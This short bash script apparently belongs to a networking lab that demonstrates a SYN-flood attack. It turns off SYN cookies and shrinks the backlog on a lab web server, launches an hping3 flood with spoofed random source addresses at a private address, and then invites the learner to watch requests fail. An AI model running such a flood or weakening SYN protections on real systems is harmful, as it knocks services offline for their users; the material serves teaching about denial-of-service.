#!/usr/bin/env bash
# The attacker floods the web server with half-open connections from invented addresses.
. "$(dirname "$0")/../lib.sh"
ip netns exec web sysctl -qw net.ipv4.tcp_syncookies=0 net.ipv4.tcp_max_syn_backlog=64
service attacker flood hping3 -q -S -p 80 -i u2000 --rand-source 10.2.0.80
sleep 4
echo "Something is broken now. On friend: for i in 1 2 3 4 5; do curl -m 2 http://10.2.0.80/; done"
